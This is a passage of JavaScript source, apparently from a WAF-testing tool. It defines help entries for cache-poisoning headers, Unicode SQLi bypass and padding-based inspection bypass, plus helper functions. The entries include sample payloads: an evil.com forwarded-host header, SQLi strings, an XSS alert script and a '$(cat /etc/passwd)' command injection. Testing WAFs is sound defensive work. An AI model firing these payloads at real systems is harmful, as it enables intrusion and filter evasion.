		note: 'Checks WAF pattern inspection of smuggling strings inside parameters/bodies; Workers fetch() cannot transmit malformed wire-level TE/CL desync frames.',
	},
	'Web Cache Poisoning': {
		title: 'Web Cache Poisoning',
		section: 'Attack Category',
		delivery: 'Header',
		summary: 'Tests whether unkeyed proxy, routing, and method-override headers commonly abused in web cache poisoning are blocked or stripped.',
		details:
			'Sends 10 Header payloads across every selected HTTP method (X-Forwarded-Host, X-Original-URL, Cache-Control, X-Forwarded-Proto, X-Host, X-Forwarded-Scheme, X-HTTP-Method-Override: PURGE, X-Forwarded-Server, X-Forwarded-Port, X-Original-Host). Includes 10 benign proxy headers for False Positive Test mode.',
		examples: [
			'X-Forwarded-Host: evil.com',
			'X-Original-URL: /admin',
			'X-HTTP-Method-Override: PURGE',
		],
		note: 'Header categories are sent directly without Encoding variations; inspect Cache HIT badges to see whether responses were served from cache.',
	},
	'UTF8/Unicode Bypass': {
		title: 'UTF8/Unicode Bypass',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether Unicode escapes, UTF-8 curly quotes, and homoglyph characters bypass SQLi/keyword normalization in the WAF.',
		details:
			'Sends 3 ParamCheck payloads (\\u0027 Unicode-escaped SQLi, UTF-8 curly quotes %E2%80%98, and Greek omega homoglyphs) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 10 benign international-text inputs (Cafe, Moscow, Tokyo, etc.) for False Positive Test mode.',
		examples: [
			'\\u0027 OR \\u00271\\u0027=\\u00271',
			'%E2%80%98 OR %E2%80%981%E2%80%99=%E2%80%991',
			'\u03A9 OR \u03A9=\u03A9',
		],
		note: 'Useful for catching WAFs that skip UTF-8/NFKC normalization and for ensuring legitimate multilingual input is not blocked in False Positive Test mode.',
	},
	'WAF Inspection Limit Bypass (Padding)': {
		title: 'WAF Inspection Limit Bypass (Padding)',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Prepends built-in 8 KB to 128 KB padding buffers to SQLi, XSS, Path Traversal, and Command Injection payloads to detect inspection size cutoffs.',
		details:
			'Sends 4 oversized ParamCheck payloads (8 KB + SQLi, 16 KB + XSS, 64 KB + Path Traversal, 128 KB + Command Injection) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 3 padded benign inputs (8 KB, 16 KB, 64 KB) for False Positive Test mode.',
		examples: [
			"<8 KB of 'a'>&test=' OR '1'='1",
			"<16 KB of 'a'>&test=<script>alert('xss')</script>",
			"<128 KB of 'a'>&test=$(cat /etc/passwd)",
		],
		note: 'Tests inspection buffer limits even without enabling the global Buffer Padding Evasion setting. Combine with POST to avoid 414 URI Too Long errors on 64 KB / 128 KB GET requests.',
	},
};

function getHelpDoc(kind, key) {
	if (typeof key !== 'string' || !key) return null;
	var map = kind === 'setting' ? SETTING_HELP_DOCS : kind === 'category' ? CATEGORY_HELP_DOCS : null;
	if (!map || !Object.prototype.hasOwnProperty.call(map, key)) return null;
	return map[key] || null;
}

function formatHelpBadge(doc) {
	if (!doc || typeof doc !== 'object') return '';
	var section = doc.section ? String(doc.section) : '';
	if (!doc.delivery) return section;
	var deliveryLabel = Object.prototype.hasOwnProperty.call(HELP_DELIVERY_LABELS, doc.delivery)
		? HELP_DELIVERY_LABELS[doc.delivery]
		: String(doc.delivery);
	if (doc.hasPathPayloads) {
		deliveryLabel += ' + Path';
	}
	return section ? section + ' \u00B7 ' + deliveryLabel : deliveryLabel;
}
